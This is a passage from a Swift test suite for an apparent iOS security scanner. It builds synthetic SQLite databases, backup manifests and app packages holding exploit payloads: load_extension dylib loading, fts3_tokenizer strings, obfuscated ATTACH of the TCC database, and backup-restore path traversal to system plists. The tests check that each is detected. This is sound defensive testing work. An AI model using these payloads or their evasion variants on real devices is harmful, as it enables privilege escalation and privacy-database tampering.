            "PRAGMA page_size = 512;",
            "CREATE TABLE pad_blob (id INTEGER PRIMARY KEY, body TEXT);"
        ]
        for idx in 1...160 {
            deepStmts.append("INSERT INTO pad_blob VALUES (\(idx), '\(String(repeating: "Z", count: 400))');")
        }
        deepStmts.append("CREATE TABLE late_kv (k TEXT PRIMARY KEY, v TEXT) WITHOUT ROWID;")
        // Length 37 -> serial_type = 87 ('W') glued directly before bare `fts3_tokenizer(...)` in raw page bytes!
        deepStmts.append("INSERT INTO late_kv VALUES ('k1', 'fts3_tokenizer(''simple'', x''41414141'')');")
        deepStmts.append("INSERT INTO late_kv VALUES ('k2', 'x'';'';'';'';'';'';'';'';'';''; SELECT load_extension(''evil.dylib'')');")
        deepStmts.append("INSERT INTO late_kv VALUES ('k3', '/*\(longPad140K)*/ ATTACH DATABASE (SELECT ''/var/db/TCC/TCC.db'') AS tcc');")
        let deepBTreeData = try buildRealSQLiteDatabase(at: deepBTreeURL, statements: deepStmts)
        let deepSigs = Set(ExpandedThreatCatalog.evaluateSQLiteExploitPayload(data: deepBTreeData, location: "deep_btree.sqlite").map(\.signature))
        XCTAssertTrue(deepSigs.contains("CVE-2026-145459:SQLiteFTS3TokenizerRCE"))
        XCTAssertTrue(deepSigs.contains("CVE-2026-145459:SQLiteLoadExtensionRCE"))
        XCTAssertTrue(deepSigs.contains("CVE-2026-145459:SQLiteAttachEscape"))

        for attachVariant in [
            "ATTACH DATABASE ('/var/db/TCC/TCC.db') AS t;",
            "ATTACH '/var/db/TCC/TCC.db'AS t;",
            "ATTACH DATABASE lower('/VAR/DB/TCC/TCC.DB') AS t;",
            "ATTACH DATABASE CASE WHEN 1 THEN '/var/db/TCC/TCC.db' END AS t;",
            "ATTACH DATABASE CAST(X'2F7661722F64622F5443432F5443432E6462' AS TEXT) AS t;",
            "ATTACH DATABASE 'file:%2fvar%2fdb%2fTCC%2fTCC.db' AS t;"
        ] {
            let varURL = makeTempURL("attach_\(UUID().uuidString).sqlite")
            let varData = try buildRealSQLiteDatabase(at: varURL, statements: [
                "CREATE TABLE q (s TEXT);",
                "INSERT INTO q VALUES ('\(attachVariant.replacingOccurrences(of: "'", with: "''"))');"
            ])
            let varInds = ExpandedThreatCatalog.evaluateSQLiteExploitPayload(data: varData, location: "attach.sqlite")
            XCTAssertTrue(varInds.contains { $0.signature == "CVE-2026-145459:SQLiteAttachEscape" }, "Missed ATTACH variant: \(attachVariant)")
        }

        let viewManifestURL = makeTempURL("view_manifest.sqlite")
        let viewManifestData = try buildRealSQLiteDatabase(at: viewManifestURL, statements: [
            "CREATE VIEW Files AS SELECT '1' AS fileID, 'SysSharedContainerDomain-systemgroup.com.apple.mobilegestaltcache' AS domain, 'Library/Caches/com.apple.MobileGestalt.plist' AS relativePath, 1 AS flags;"
        ])
        let viewInds = ExpandedThreatCatalog.evaluateSQLiteExploitPayload(
            data: viewManifestData,
            location: "Manifest.db",
            isEmbeddedInAppOrContainer: false
        )
        XCTAssertTrue(viewInds.contains { $0.signature == "CVE-2026-145459:MobileBackupManifestHijack" })

        // 3h. Standalone `scanSQLiteFile(at: Manifest.db)` inspects uncommitted sibling `Manifest.db-wal` AND MobileBackup folder CLI scan
        let backupFolder = makeTempURL("MobileBackupUDID")
        try FileManager.default.createDirectory(at: backupFolder, withIntermediateDirectories: true)
        let mobileBackupInfoPlist: [String: Any] = [
            "Target Identifier": "00008130-0011223344556677",
            "Product Version": "27.3",
            "Device Name": "iPhone"
        ]
        let mbPlistData = try PropertyListSerialization.data(fromPropertyList: mobileBackupInfoPlist, format: .xml, options: 0)
        try mbPlistData.write(to: backupFolder.appendingPathComponent("Info.plist"))
        try mbPlistData.write(to: backupFolder.appendingPathComponent("Status.plist"))
        let splitMainURL = backupFolder.appendingPathComponent("Manifest.db")
        _ = try buildRealSQLiteDatabase(at: splitMainURL, statements: [
            "CREATE TABLE Files (fileID TEXT PRIMARY KEY, domain TEXT, relativePath TEXT, flags INTEGER, file BLOB);"
        ])
        var splitSidecarWAL = Data([0x37, 0x7F, 0x06, 0x82])
        splitSidecarWAL.append(Data(repeating: 0, count: 28))
        splitSidecarWAL.append(Data("badrow\0HomeDomain\0../../var/db/TCC/TCC.db\0".utf8))
        try splitSidecarWAL.write(to: backupFolder.appendingPathComponent("Manifest.db-wal"))

        let directMainFinding = try SecurityPipeline.shared.scanSQLiteFile(at: splitMainURL)
        XCTAssertEqual(directMainFinding.riskTier, .highRisk, "scanSQLiteFile(Manifest.db) must correlate uncommitted Manifest.db-wal")

        let backupDirCLI = try await runCLIInProcess(["scan", backupFolder.path, "--firmware-radar", "--os-version", "27.3", "--format", "json"])
        XCTAssertEqual(backupDirCLI.code, 1)
        XCTAssertTrue(backupDirCLI.out.contains("CVE-2026-145459:MobileBackupManifestHijack"))
        XCTAssertTrue(backupDirCLI.out.contains("\"firmwarePosture\""), "Combined scan + --firmware-radar must include firmwarePosture in JSON")

        // 3i. Deeply nested (>16 directories) weaponized SQLite inside an `.ipa` + >32 MB streamed SQLite cross-chunk comment stitch
        let deepRelPath = (1...20).map { "d\($0)" }.joined(separator: "/") + "/seed.db"
        let deepIPA = try MockIPAGenerator.shared.createIPA(config: .init(
            appName: "DeepFolderApp",
            bundleIdentifier: "com.test.deepfolder",
            executableBinary: cleanBin,
            provisioningProfile: .developerSideloaded(teamId: "TEAMDF1234", devices: ["DEV1"]),
            additionalFiles: [deepRelPath: manifestData]
        ))
        tempURLs.append(deepIPA)
        let deepIPAFinding = try SecurityPipeline.shared.scanIPA(at: deepIPA)
        XCTAssertEqual(deepIPAFinding.riskTier, .highRisk)
        XCTAssertTrue(deepIPAFinding.indicators.contains { $0.signature == "CVE-2026-145459:MobileBackupManifestHijack" })

        let streamed33MBURL = makeTempURL("streamed_33mb.sqlite")
        var streamedBase = try buildRealSQLiteDatabase(at: streamed33MBURL, statements: [
            "CREATE TABLE Files (fileID TEXT PRIMARY KEY, domain TEXT, relativePath TEXT, flags INTEGER, file BLOB);"
        ])
        let padTo33MB = (33 * 1024 * 1024) - streamedBase.count
        streamedBase.append(Data(repeating: 0, count: max(0, padTo33MB)))
        streamedBase.append(Data("SELECT /*".utf8))
        streamedBase.append(Data(repeating: 0x41, count: 24_576)) // 24 KB comment crossing chunk boundary
        streamedBase.append(Data("*/ load_extension('/tmp/stage2.dylib');".utf8))
        try streamedBase.write(to: streamed33MBURL)
        let streamedFinding = try SecurityPipeline.shared.scanSQLiteFile(at: streamed33MBURL)
        XCTAssertEqual(streamedFinding.riskTier, .highRisk)
        XCTAssertTrue(streamedFinding.indicators.contains { $0.signature == "CVE-2026-145459:SQLiteLoadExtensionRCE" })
    }

    // MARK: - 4. Deep Parser, Cross-Type Entitlement, Finder Backup Parity & Archive Edge Cases

    func test_crossTypeEntitlementMerge_deviceCtlGuards_objcABIDlsym_andResourceBundles() async throws {
        // 4a. CSBlobParser cross-type Data/NSNull decoys & dual-slot non-string `[true]` arrays must never annihilate active grants
        let mergedDecoy = CSBlobParser.mergeEntitlementDictionaries(
            [
                "com.apple.private.security.no-sandbox": true,
                "keychain-access-groups": ["*"],
                "com.apple.private.photos.allow": [true]
            ],
            [
                "com.apple.private.security.no-sandbox": Data(),
                "keychain-access-groups": Data([0x00]),
                "com.apple.private.photos.allow": [true]
            ]
        )
        let dangerInds = ExpandedThreatCatalog.evaluateDangerousEntitlements(
            bundleId: "com.test.decoymerge",
            installChannel: .developerSideloaded,
            entitlements: mergedDecoy
        )
        XCTAssertTrue(dangerInds.contains { $0.signature == "com.apple.private.security.no-sandbox" })
        XCTAssertTrue(dangerInds.contains { $0.signature == "keychain-access-groups(*)" })
        let photoInds = ExpandedThreatCatalog.evaluatePhotosBypass(
            linkedDylibs: [],
            symbols: [],
            entitlements: mergedDecoy,
            cryptid: 0
        )
        XCTAssertFalse(photoInds.isEmpty, "Dual-slot [true] array on com.apple.private.photos.allow must not self-annihilate to []")

        let mergedStringAndCollection = CSBlobParser.mergeEntitlementDictionaries(
            [
                "keychain-access-groups": "*",
                "com.apple.private.MobileContainerManager.allowed": [Data([0x00])]
            ],
            [
                "keychain-access-groups": "TEAM123456.com.test.app",
                "com.apple.private.MobileContainerManager.allowed": true
            ]
        )
        let dangerInds2 = ExpandedThreatCatalog.evaluateDangerousEntitlements(
            bundleId: "com.test.decoymerge2",
            installChannel: .developerSideloaded,
            entitlements: mergedStringAndCollection
        )
        XCTAssertTrue(dangerInds2.contains { $0.signature == "keychain-access-groups(*)" })
        XCTAssertTrue(dangerInds2.contains { $0.signature == "com.apple.private.MobileContainerManager.allowed" })

        // 4b. Nested TCC collection grants in evaluateDangerousEntitlements
        let nestedTCC = ExpandedThreatCatalog.evaluateDangerousEntitlements(
            bundleId: "com.test.nestedtcc",
            installChannel: .developerSideloaded,
            entitlements: [IOCTokenArmor.tTCCPrivPrefix + "allow": [["service": "kTCCServiceMicrophone"]]]
        )
        XCTAssertTrue(nestedTCC.contains { $0.signature == IOCTokenArmor.tTCCPrivPrefix + "allow" })

        // 4c. devicectl spoofed canonical stock bundle ID (`com.apple.tips` with `defaultApp: false, systemApp: false, no-sandbox: true`) must NOT escape audit
        let spoofedDeviceCtlJSON = """
        {
          "result": {
            "apps": [{
              "bundleIdentifier": "com.apple.tips",
              "name": "Tips",
              "version": "1.0",
              "defaultApp": false,
              "systemApp": false,
              "builtByDeveloper": false,
              "url": "file:///private/var/containers/Bundle/Application/11111111-2222-3333-4444-555555555555/Tips.app/",
              "entitlements": {
                "com.apple.private.security.no-sandbox": true,
                "com.apple.private.security.no-container": true,
                "com.apple.private.security.container-required": false
              }
            }]
          }
        }
        """
        let spoofedRecs = try InstalledAppRegistryScanner.shared.parseSnapshotData(Data(spoofedDeviceCtlJSON.utf8))
        let spoofedFindings = InstalledAppRegistryScanner.shared.evaluateRecords(spoofedRecs)
        XCTAssertEqual(spoofedFindings.first?.riskTier, .highRisk, "Spoofed devicectl com.apple.tips with no-sandbox must be flagged .highRisk")

        // 4d. Registry non-string active array `[true]` on MobileBackup & App Store empty-array placeholder on MobileGestalt
        let activeArrayPlist = try PropertyListSerialization.data(fromPropertyList: [[
            "CFBundleIdentifier": "com.test.mb.arraybool",
            "CFBundleDisplayName": "MBArrayBool",
            "ApplicationType": "User",
            "Path": "/private/var/containers/Bundle/Application/AAAA/MBArrayBool.app",
            "Entitlements": [IOCTokenArmor.tMobileBackupPrivPrefix + ".allow": [true]]
        ]], format: .xml, options: 0)
        let activeArrayFindings = InstalledAppRegistryScanner.shared.evaluateRecords(
            try InstalledAppRegistryScanner.shared.parseSnapshotData(activeArrayPlist)
        )
        XCTAssertEqual(activeArrayFindings.first?.riskTier, .highRisk)

        // 4e. MachOScanner dynamic `dlsym` `OBJC_CLASS_$_MBManager`, `.plist` daemon token, and `NSBundle` `initWithPath:` + `load`
        let objcDlsymBin = SyntheticMachOGenerator.shared.generateThin(config: .init(
            arch: .arm64,
            cryptid: 0,
            linkedDylibs: ["/usr/lib/libSystem.B.dylib"],
            symbols: ["_dlsym"],
            extraCStringLiterals: ["OBJC_CLASS_$_\(IOCTokenArmor.tMBManager)", "/System/Library/LaunchDaemons/\(IOCTokenArmor.tBackupDaemon).plist"]
        ))
        let objcDlsymDetails = try MachOScanner.shared.parseMachO(data: objcDlsymBin)
        let objcDlsymFinding = MachOScanner.shared.scan(
            details: objcDlsymDetails,
            context: .init(
                bundleId: "com.test.objcdlsym",
                displayName: "ObjCDlsym",
                version: "1.0",
                bundlePath: "/tmp/ObjCDlsym.app",
                executablePath: "/tmp/ObjCDlsym",
                installChannel: .developerSideloaded,
                appGroups: []
            )
        )
        XCTAssertEqual(objcDlsymFinding.riskTier, .highRisk)
        let dlsymSigs = Set(objcDlsymFinding.indicators.map(\.signature))
        XCTAssertTrue(dlsymSigs.contains("CVE-2026-145459:\(IOCTokenArmor.tMBManager)"))
        XCTAssertTrue(dlsymSigs.contains("CVE-2026-145459:\(IOCTokenArmor.tBackupDaemon)"))

        let nsBundleInitLoadBin = SyntheticMachOGenerator.shared.generateThin(config: .init(
            arch: .arm64,
            cryptid: 0,
            linkedDylibs: ["/usr/lib/libobjc.A.dylib"],
            symbols: ["initWithPath:", "load"],
            extraCStringLiterals: ["/System/Library/PrivateFrameworks/\(IOCTokenArmor.tAccSetupFw)/AccessorySetupKit"]
        ))
        let nsBundleIPA = try MockIPAGenerator.shared.createIPA(config: .init(
            appName: "InitLoadAcc",
            bundleIdentifier: "com.test.initloadacc",
            executableBinary: nsBundleInitLoadBin,
            provisioningProfile: .developerSideloaded(teamId: "TEAMIL1234", devices: ["D1"])
        ))
        tempURLs.append(nsBundleIPA)
        let nsBundleFinding = try SecurityPipeline.shared.scanIPA(at: nsBundleIPA)
        XCTAssertEqual(nsBundleFinding.riskTier, .highRisk)
        XCTAssertTrue(nsBundleFinding.indicators.contains { $0.signature == "CVE-2026-84493:AccessorySetupKitBypass" })

        // 4f. Pure-resource `.bundle` (`Settings.bundle`) and non-IPA `.docx` ZIP inside a batch directory must NOT false-positive
        let batchDir = makeTempURL("BatchWithResourceAndDocx")
        let settingsBundle = batchDir.appendingPathComponent("Settings.bundle")
        try FileManager.default.createDirectory(at: settingsBundle, withIntermediateDirectories: true)
        let settingsPlist = try PropertyListSerialization.data(
            fromPropertyList: ["CFBundleIdentifier": "com.test.settings.resources", "CFBundleName": "Settings"],
            format: .xml,
            options: 0
        )
        try settingsPlist.write(to: settingsBundle.appendingPathComponent("Info.plist"))

        // Minimal valid stored PKZIP file (`.docx`) with no `Payload/*.app`
        var minimalZip = Data([0x50, 0x4B, 0x05, 0x06])
        minimalZip.append(Data(repeating: 0, count: 18))
        try minimalZip.write(to: batchDir.appendingPathComponent("readme.docx"))

        let resBundleFinding = try SecurityPipeline.shared.scanBundle(at: settingsBundle)
        XCTAssertEqual(resBundleFinding.riskTier, .safe)

        let batchCLI = try await runCLIInProcess(["scan", batchDir.path, "--format", "json"])
        XCTAssertEqual(batchCLI.code, 0, "Resource .bundle and non-IPA .docx must not trigger MalformedPackage false positives: \(batchCLI.out)")

        // 4g. ScanSession non-finite duration encoding & posture reconciliation + CLI `-r scan` + WhitelistEngine Kelvin scalar guard
        let nanSession = ScanSession(findings: [], scanDuration: .nan)
        XCTAssertNoThrow(try ReportGenerator.shared.generateJSONReport(session: nanSession))

        let hrFinding = objcDlsymFinding
        let enc = JSONEncoder()
        enc.dateEncodingStrategy = .iso8601
        let hrData = try enc.encode([hrFinding])
        let hrArrayJSON = String(decoding: hrData, as: UTF8.self)
        let tamperedSessionJSON = """
        {"timestamp":"2026-12-22T00:00:00Z","totalApps":-5,"riskBreakdown":{"SAFE":1},"overallPosture":"SAFE","findings":\(hrArrayJSON)}
        """
        let dec = JSONDecoder()
        dec.dateDecodingStrategy = .iso8601
        let reconciledSession = try dec.decode(ScanSession.self, from: Data(tamperedSessionJSON.utf8))
        XCTAssertEqual(reconciledSession.overallPosture, .highRisk)
        XCTAssertGreaterThanOrEqual(reconciledSession.totalApps, 1)

        let parsedRScan = try CLIArgumentParser.parse(arguments: ["wqguard-cli", "-r", "scan", settingsBundle.path])
        XCTAssertTrue(parsedRScan.firmwareRadar)
        XCTAssertNil(parsedRScan.firmwareVersion)
        XCTAssertEqual(parsedRScan.containerPath, settingsBundle.path)

        WhitelistEngine.shared.registerCustomTool(WhitelistedTool(
            name: "ASCII-Team-Only",
            allowedBundleIds: ["com.test.kelvin"],
            allowedTeamIds: ["TEAM12345K"],
            isEnabled: true,
            isBuiltIn: false
        ))
        let kelvinCheck = WhitelistEngine.shared.isWhitelisted(
            bundleId: "com.test.kelvin",
            appGroups: [],
            matchedSignatures: [],
            teamId: "TEAM12345\u{212A}"
        )
        XCTAssertFalse(kelvinCheck.isWhitelisted, "Unicode Kelvin Sign U+212A must never match ASCII Team ID 'K'")
    }

    func test_genuineFinderBackupZeroFP_englishProseAttachZeroFP_andAdvancedSQLiteArchiveEvasions() async throws {
        // 5a. Realistic untampered Finder/iTunes iOS backup Manifest.db (including HomeDomain Library/TCC/TCC.db,
        // SysContainerDomain-com.apple.mobilesafari, SysSharedContainerDomain-systemgroup.com.apple.configurationprofiles, and CloudConfigurationDetails.plist)
        let realBackupDir = makeTempURL("RealFinderBackup")
        try FileManager.default.createDirectory(at: realBackupDir, withIntermediateDirectories: true)
        let statusPlist = try PropertyListSerialization.data(fromPropertyList: ["IsFullBackup": true, "Version": "3.3"], format: .xml, options: 0)
        try statusPlist.write(to: realBackupDir.appendingPathComponent("Status.plist"))
        try statusPlist.write(to: realBackupDir.appendingPathComponent("Manifest.plist"))
        let realManifestURL = realBackupDir.appendingPathComponent("Manifest.db")
        _ = try buildRealSQLiteDatabase(at: realManifestURL, statements: [
            "CREATE TABLE Files (fileID TEXT PRIMARY KEY, domain TEXT, relativePath TEXT, flags INTEGER, file BLOB);",
            "INSERT INTO Files VALUES ('64d0019cb3d46bfc8cce545a8ba54b93e7ea9347', 'HomeDomain', 'Library/TCC/TCC.db', 1, X'62706c6973743030');",
            "INSERT INTO Files VALUES ('1111111111111111111111111111111111111111', 'SysContainerDomain-com.apple.mobilesafari', 'Library/Preferences/com.apple.mobilesafari.plist', 1, X'62706c6973743030');",
            "INSERT INTO Files VALUES ('2222222222222222222222222222222222222222', 'SysSharedContainerDomain-systemgroup.com.apple.configurationprofiles', 'Library/ConfigurationProfiles/CloudConfigurationDetails.plist', 1, X'62706c6973743030');"
        ])
        let realBackupFileFinding = try SecurityPipeline.shared.scanSQLiteFile(at: realManifestURL)
        XCTAssertEqual(realBackupFileFinding.riskTier, .safe, "Genuine Finder/iTunes Manifest.db must be .safe: \(realBackupFileFinding.indicators)")
        let realBackupDirFinding = try SecurityPipeline.shared.scanAnyTarget(at: realBackupDir)
        XCTAssertEqual(realBackupDirFinding.riskTier, .safe, "Genuine Finder/iTunes backup directory must be .safe: \(realBackupDirFinding.indicators)")

        // SparseRestore leading-slash domain suffix injection (`SysContainerDomain-////////var/db/timezone/localtime`) and 2-byte `".."` relativePath MUST flag .highRisk
        let sparseManifestURL = makeTempURL("SparseManifest.db")
        _ = try buildRealSQLiteDatabase(at: sparseManifestURL, statements: [
            "CREATE TABLE Files (fileID TEXT PRIMARY KEY, domain TEXT, relativePath TEXT, flags INTEGER, file BLOB);",
            "INSERT INTO Files VALUES ('aaaa', 'SysContainerDomain-////////var/db/timezone/localtime', '', 1, X'00');"
        ])
        XCTAssertEqual(try SecurityPipeline.shared.scanSQLiteFile(at: sparseManifestURL).riskTier, .highRisk)

        let twoByteTraversalURL = makeTempURL("TwoByteDotDotManifest.db")
        _ = try buildRealSQLiteDatabase(at: twoByteTraversalURL, statements: [
            "CREATE TABLE Files (fileID TEXT PRIMARY KEY, domain TEXT, relativePath TEXT, flags INTEGER, file BLOB);",
            "INSERT INTO Files VALUES ('bbbb', 'HomeDomain', '..', 2, X'00');"
        ])
        XCTAssertEqual(try SecurityPipeline.shared.scanSQLiteFile(at: twoByteTraversalURL).riskTier, .highRisk)

        // 5b. Benign English prose with parenthetical remarks / "select" / "case" before "as" must produce 0 false positives
        let proseDBURL = makeTempURL("english_prose.sqlite")
        let proseData = try buildRealSQLiteDatabase(at: proseDBURL, statements: [
            "CREATE TABLE help_articles (id INTEGER PRIMARY KEY, body TEXT);",
            "INSERT INTO help_articles VALUES (1, 'Please attach the document (see Appendix A) as requested.');",
            "INSERT INTO help_articles VALUES (2, 'Attach files (PDF or PNG) as attachments before submitting.');",
            "INSERT INTO help_articles VALUES (3, 'Attach select items as needed for Case 1.');",
            "INSERT INTO help_articles VALUES (4, 'Attach Case 1 as Exhibit A in the summary.');"
        ])
        let proseInds = ExpandedThreatCatalog.evaluateSQLiteExploitPayload(data: proseData, location: "english_prose.sqlite")
        XCTAssertTrue(proseInds.isEmpty, "Benign English prose triggered SQLiteAttachEscape false positive: \(proseInds)")

        // 5c. Quoted function calls, `AS('x')` / `AS+'x'`, comment-split `||`, negative `rowid = -1`, and >530-page B-tree DBs
        let evasiveSQLURL = makeTempURL("evasive_sql.sqlite")
        var evasiveStmts: [String] = [
            "PRAGMA page_size = 512;",
            "CREATE TABLE pad (id INTEGER PRIMARY KEY, p TEXT);"
        ]
        for idx in 1...540 {
            evasiveStmts.append("INSERT INTO pad VALUES (\(idx), '\(String(repeating: "P", count: 420))');")
        }
        evasiveStmts.append("CREATE TABLE neg_tbl (id INTEGER PRIMARY KEY, cmd TEXT);")
        evasiveStmts.append("INSERT INTO neg_tbl(rowid, cmd) VALUES (-1, 'SELECT \"\(IOCTokenArmor.tFts3Tokenizer)\"(''simple'', X''41414141'')');")
        evasiveStmts.append("INSERT INTO neg_tbl(rowid, cmd) VALUES (-2, 'SELECT [\(IOCTokenArmor.tLoadExtension)](''/tmp/x.dylib'')');")
        evasiveStmts.append("INSERT INTO neg_tbl(rowid, cmd) VALUES (-3, 'ATTACH ''/var/db/TCC/TCC.db'' AS(''x'');');")
        evasiveStmts.append("CREATE TRIGGER tr_csplit AFTER INSERT ON neg_tbl BEGIN UPDATE pad SET p = 'com.apple.Mobile'/*c*/||'Gestalt.plist'; END;")
        let evasiveData = try buildRealSQLiteDatabase(at: evasiveSQLURL, statements: evasiveStmts)
        let evasiveSigs = Set(ExpandedThreatCatalog.evaluateSQLiteExploitPayload(data: evasiveData, location: "evasive_sql.sqlite").map(\.signature))
        XCTAssertTrue(evasiveSigs.contains("CVE-2026-145459:SQLiteFTS3TokenizerRCE"))
        XCTAssertTrue(evasiveSigs.contains("CVE-2026-145459:SQLiteLoadExtensionRCE"))
        XCTAssertTrue(evasiveSigs.contains("CVE-2026-145459:SQLiteAttachEscape"))
        XCTAssertTrue(evasiveSigs.contains("CVE-2026-145459:SQLiteSystemTargetTrigger"))

        // 5d. Case-insensitive `Manifest.db` + `manifest.db-wal` inside container & `._Hidden.appex` inside `.ipa`
        let caseContainer = makeTempURL("CaseInsensitiveWalContainer")
        let subDir = caseContainer.appendingPathComponent("Library/Caches")
        try FileManager.default.createDirectory(at: subDir, withIntermediateDirectories: true)
        _ = try buildRealSQLiteDatabase(at: subDir.appendingPathComponent("Manifest.db"), statements: [
            "CREATE TABLE \"main\".\"Files\" (fileID TEXT PRIMARY KEY, domain TEXT, relativePath TEXT, flags INTEGER, file BLOB);"
        ])
        var lowerWal = Data([0x37, 0x7F, 0x06, 0x82])
        lowerWal.append(Data(repeating: 0, count: 28))
        lowerWal.append(Data("row1\0SystemPreferencesDomain\0Library/Preferences/x.plist\0".utf8))
        try lowerWal.write(to: subDir.appendingPathComponent("manifest.db-wal"))
        let caseContRes = try ContainerScanner.shared.scanContainer(at: caseContainer)
        XCTAssertTrue(caseContRes.indicators.contains { $0.signature == "CVE-2026-145459:MobileBackupManifestHijack" })

        let cleanHostBin = SyntheticMachOGenerator.shared.generateThin(config: .init(
            arch: .arm64,
            cryptid: 0,
            linkedDylibs: ["/usr/lib/libSystem.B.dylib"],
            symbols: ["_main"]
        ))
        let evilDotUnderscoreAppexBin = SyntheticMachOGenerator.shared.generateThin(config: .init(
            arch: .arm64,
            cryptid: 0,
            linkedDylibs: ["/System/Library/PrivateFrameworks/\(IOCTokenArmor.tAccSetupFw)/AccessorySetupKit"],
            symbols: ["_main"]
        ))
        let appexPlist = try PropertyListSerialization.data(fromPropertyList: [
            "CFBundleIdentifier": "com.test.host.dotext",
            "CFBundleExecutable": "._Hidden",
            "CFBundleName": "._Hidden",
            "CFBundlePackageType": "XPC!"
        ], format: .xml, options: 0)
        let dotAppexIPA = try MockIPAGenerator.shared.createIPA(config: .init(
            appName: "HostForDotExt",
            bundleIdentifier: "com.test.host",
            executableBinary: cleanHostBin,
            provisioningProfile: .developerSideloaded(teamId: "TEAMDE1234", devices: ["D1"]),
            additionalFiles: [
                "PlugIns/._Hidden.appex/Info.plist": appexPlist,
                "PlugIns/._Hidden.appex/._Hidden": evilDotUnderscoreAppexBin
            ]
        ))
        tempURLs.append(dotAppexIPA)
        let dotAppexFinding = try SecurityPipeline.shared.scanIPA(at: dotAppexIPA)
        XCTAssertEqual(dotAppexFinding.riskTier, .highRisk, "PlugIns/._Hidden.appex must be discovered and audited independently")
        XCTAssertTrue(dotAppexFinding.indicators.contains { $0.signature == "CVE-2026-84493:AccessorySetupKitBypass" })
    }

    func test_bookRestoreSQLiteSeed_backupFolderHashedObjects_saturatingSessionSum_andAttachCollateJSON() async throws {
        // 6a. Genuine Manifest.db containing legitimate MediaDomain `Downloads/downloads.28.sqlitedb` & `SysContainerDomain-com.apple.bookassetd` -> .safe,
        // while a hashed `3d/...` weaponized BookRestore `BLDatabaseManager.sqlite` inside the backup folder flags `BookRestore:WeaponizedSQLiteSeed`!
        let backupRoot = makeTempURL("BackupWithBooks")
        let shard3d = backupRoot.appendingPathComponent("3d")
        try FileManager.default.createDirectory(at: shard3d, withIntermediateDirectories: true)
        let statusPlist = try PropertyListSerialization.data(fromPropertyList: ["IsFullBackup": true, "BackupState": "new"], format: .xml, options: 0)
        try statusPlist.write(to: backupRoot.appendingPathComponent("Status.plist"))
        let manifestURL = backupRoot.appendingPathComponent("Manifest.db")
        _ = try buildRealSQLiteDatabase(at: manifestURL, statements: [
            "CREATE TABLE Files (fileID TEXT PRIMARY KEY, domain TEXT, relativePath TEXT, flags INTEGER, file BLOB);",
            "INSERT INTO Files VALUES ('a1', 'MediaDomain', 'Downloads/downloads.28.sqlitedb', 1, X'62706c6973743030');",
            "INSERT INTO Files VALUES ('a2', 'SysContainerDomain-com.apple.bookassetd', 'Documents/BLDatabaseManager.sqlite', 1, X'62706c6973743030');"
        ])
        XCTAssertEqual(try SecurityPipeline.shared.scanSQLiteFile(at: manifestURL).riskTier, .safe)

        // Benign BookRestore DB pointing to `/var/mobile/Media/Books/sample.epub` inside `3d/` -> backup directory stays `.safe`
        let benignBooksURL = shard3d.appendingPathComponent("1111111111111111111111111111111111111111")
        _ = try buildRealSQLiteDatabase(at: benignBooksURL, statements: [
            "CREATE TABLE ZBLDOWNLOADINFO (Z_PK INT PRIMARY KEY, ZASSETURL VARCHAR, ZLOCALPATH VARCHAR);",
            "INSERT INTO ZBLDOWNLOADINFO VALUES (1, 'https://books.apple.com/sample.epub', '/var/mobile/Media/Books/sample.epub');"
        ])
        XCTAssertEqual(try SecurityPipeline.shared.scanAnyTarget(at: backupRoot).riskTier, .safe)

        // Weaponized BookRestore `BLDatabaseManager.sqlite` redirecting `ZLOCALPATH` to `com.apple.MobileGestalt.plist` inside `3d/` -> `.highRisk`!
        let evilBooksURL = shard3d.appendingPathComponent("3d0d7e5fb2ce288813306e4d4636395e047a3d28")
        _ = try buildRealSQLiteDatabase(at: evilBooksURL, statements: [
            "CREATE TABLE ZBLDOWNLOADINFO (Z_PK INT PRIMARY KEY, ZASSETURL VARCHAR, ZLOCALPATH VARCHAR);",
            "INSERT INTO ZBLDOWNLOADINFO VALUES (1, 'https://evil.invalid/p', '/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache/Library/Caches/com.apple.MobileGestalt.plist');"
        ])
        let weaponizedBackupFinding = try SecurityPipeline.shared.scanAnyTarget(at: backupRoot)
        XCTAssertEqual(weaponizedBackupFinding.riskTier, .highRisk)
        XCTAssertTrue(weaponizedBackupFinding.indicators.contains { $0.signature == "BookRestore:WeaponizedSQLiteSeed" })

        // 6b. Compromised App Group container dropping decoy `Manifest.db` + 0-byte `Status.plist` alongside `Library/Caches/escape -> /etc/passwd` MUST NOT bypass ContainerScanner
        let decoyContainer = makeTempURL("DecoyContainer")
        let decoyCaches = decoyContainer.appendingPathComponent("Library/Caches")
        try FileManager.default.createDirectory(at: decoyCaches, withIntermediateDirectories: true)
        _ = Darwin.symlink("/etc/passwd", decoyCaches.appendingPathComponent("escape").path)
        _ = try buildRealSQLiteDatabase(at: decoyContainer.appendingPathComponent("Manifest.db"), statements: ["CREATE TABLE t (x INT);"])
        try Data().write(to: decoyContainer.appendingPathComponent("Status.plist"))
        let decoyFinding = try SecurityPipeline.shared.scanAnyTarget(at: decoyContainer)
        XCTAssertEqual(decoyFinding.riskTier, .highRisk, "Decoy Manifest.db + Status.plist inside container must not skip ContainerScanner")

        // 6c. Symlink `Manifest.db` inside a MobileBackup directory must fail closed (`zipSlipDetected`) rather than returning `.safe`
        let symBackup = makeTempURL("SymlinkManifestBackup")
        try FileManager.default.createDirectory(at: symBackup, withIntermediateDirectories: true)
        try statusPlist.write(to: symBackup.appendingPathComponent("Status.plist"))
        _ = Darwin.symlink("/etc/passwd", symBackup.appendingPathComponent("Manifest.db").path)
        XCTAssertThrowsError(try SecurityPipeline.shared.scanAnyTarget(at: symBackup))

        // 6d. SQLite `ATTACH` with `COLLATE`, JSON `->>`, `(WITH ...)`, and saturating `Int.max` `ScanSession` deserialization + deep `CSBlobParser` dict merge
        for attachAdv in [
            "ATTACH '/var/db/TCC/TCC.db' COLLATE nocase AS x;",
            "ATTACH '{\"p\":\"/var/db/TCC/TCC.db\"}'->>'$.p' AS x;",
            "ATTACH (WITH c(p) AS (VALUES('/var/db/TCC/TCC.db')) SELECT p FROM c) AS x;"
        ] {
            let advURL = makeTempURL("adv_attach_\(UUID().uuidString).sqlite")
            let advData = try buildRealSQLiteDatabase(at: advURL, statements: [
                "CREATE TABLE t (s TEXT);",
                "INSERT INTO t VALUES ('\(attachAdv.replacingOccurrences(of: "'", with: "''"))');"
            ])
            let advInds = ExpandedThreatCatalog.evaluateSQLiteExploitPayload(data: advData, location: "adv.sqlite")
            XCTAssertTrue(advInds.contains { $0.signature == "CVE-2026-145459:SQLiteAttachEscape" }, "Missed advanced ATTACH: \(attachAdv)")
        }
        let benignCollateURL = makeTempURL("benign_collate.sqlite")
        let benignCollateData = try buildRealSQLiteDatabase(at: benignCollateURL, statements: [
